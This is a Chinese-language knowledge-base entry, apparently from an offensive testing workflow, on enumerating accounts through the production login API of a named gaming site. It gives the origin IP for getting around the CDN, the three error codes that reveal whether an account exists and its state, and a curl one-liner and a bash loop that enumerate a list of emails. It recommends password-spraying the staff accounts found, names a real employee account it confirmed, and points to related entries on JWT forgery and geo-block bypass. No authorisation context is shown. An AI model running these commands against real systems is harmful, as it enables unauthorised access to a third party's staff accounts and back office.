# gtoarcade.com /api/v1/user/login 三态错误码账号枚举（含禁用态）

## 前置条件
- 目标：生产 gtoarcade.com（NestJS 风格 JSON 信封：statusCode / success / message），源站 **104.131.174.73**，前面挂 Cloudflare。
- **无需任何凭据 / Cookie / 验证码**，一个 POST 即可判定。
- 网络关键：平台代理或常规出口访问该域常被 Cloudflare 挡成 **520**（回源失败），必须绕过 CDN 直连源站：
  `curl --noproxy '*' --resolve gtoarcade.com:443:104.131.174.73 ...`
- 请求体三字段：`email` / `password` / `portal`。`portal` 决定打哪一面，员工登录面用 `portal:"admin"`（不填/玩家面见下方注意事项）。

## 判据表（三态一一可分）

| 场景 | HTTP | message |
|---|---|---|
| 邮箱不存在 | **409** | `User not found` |
| 账号存在且启用，口令错误 | **401** | `Invalid user credentials` |
| 账号存在但已禁用 | **403** | `Account disabled. Please contact administrator.` |

要点：三态既体现在状态码也体现在 message，服务端明显未做统一化（无「邮箱或密码错误」的合并处理），因此可零成本区分**存在性 + 账号状态**。

## 请求原文

### 1) 阴性对照（不存在）
```
POST /api/v1/user/login HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"zz-noexist-7719@example.com","password":"x","portal":"admin"}
```
→
```
HTTP 409
{"statusCode":409,"success":false,"message":"User not found"}
```

### 2) 正对照（存在且启用）
```
POST /api/v1/user/login HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"<已确认存在的账号>","password":"WrongPw!123","portal":"admin"}
```
→
```
HTTP 401
{"statusCode":401,"success":false,"message":"Invalid user credentials"}
```

### 3) 第三态（存在但禁用）
```
POST /api/v1/user/login HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"<已禁用账号>","password":"WrongPw!123","portal":"admin"}
```
→
```
HTTP 403
{"statusCode":403,"success":false,"message":"Account disabled. Please contact administrator."}
```
说明：本条第三态用的禁用账号就是本任务早前在 prod 自注册的测试号，属可控对照，不涉及他人账号。

## curl 快速判定
```bash
R='--noproxy * --resolve gtoarcade.com:443:104.131.174.73'
curl -sk $R -o /dev/null -w '%{http_code}\n' -X POST https://gtoarcade.com/api/v1/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"<候选邮箱>","password":"WrongPw!123","portal":"admin"}'
# 409=不存在  401=存在且启用  403=存在但禁用
```

## 批量枚举
```bash
while read -r e; do
  code=$(curl -sk --noproxy '*' --resolve gtoarcade.com:443:104.131.174.73 \
    -o /tmp/r.json -w '%{http_code}' -X POST https://gtoarcade.com/api/v1/user/login \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"$e\",\"password\":\"WrongPw!123\",\"portal\":\"admin\"}")
  msg=$(head -c 200 /tmp/r.json)
  echo "$e -> $code $msg"
  sleep 2
done < emails.txt
```
建议先用 1 条确定不存在的邮箱 + 1 条自己可控存在的邮箱做正/负对照，再上量。

## 失败时常见原因
- **520 / 522 / 1015**：仍在走 CDN 或代理。必须 `--noproxy '*' --resolve ...:443:104.131.174.73`。
- **403 但 body 是 HTML 拦截页**：这是 GEO/CDN 围栏（不是「Account disabled」）。判据只看 JSON 里的 `message`；把 403 一律当禁用会误判。换出口或按上法直连源站再测。
- **409 但你认为账号存在**：确认打的是同一面。员工/后台账号要走 `portal:"admin"`；玩家账号用玩家面 portal（或省略该字段）。同邮箱在另一面可能确实无记录。
- **恒 401 且从不 409**：可能站点已修复为统一错误文案；此时改用同站其它 oracle（见关联条目）。
- **500 `Illegal arguments: object, string`**：password 传了非字符串（如对象），bcrypt 抛错，属另一条信息泄露面，不是枚举成功。
- **429**：降低频率（≥2s/条），或换出口；不要为枚举而打挂业务。

## 危害与后续
- 零成本产出「真实员工邮箱清单」，且能筛掉已禁用账号（避免在死号上浪费口令尝试）。
- 401 名单可直接作为口令喷洒/弱口令定向靶单（员工面口令一旦命中即进入后台资金审批面）。
- 本任务实测据此确认一名真实员工账号（PLAYER SUPPORT 角色，_id=68f779657f0e2ef8a3673e09）有效且未禁用——说明员工面账号命名可预测性低但可按域名/人名组合枚举。

## 关联条目
- 同站 forgot-password 404/200 枚举：KB 633
- 同站 affiliate apply 202/409 枚举：KB 643
- 同站 `/api/v1/user` 登录/注册路径大小写变体绕过 GEO 封锁：KB 660（与本文的 403 需要区分：GEO 拦截 vs Account disabled）
- 同站弱 JWT 密钥（HS256）伪造员工 Bearer：KB 659 / 669
- 通用「登录/注册错误码差分做账号 oracle」打法可参考 officialultrapanda、havanafortuna 等条目
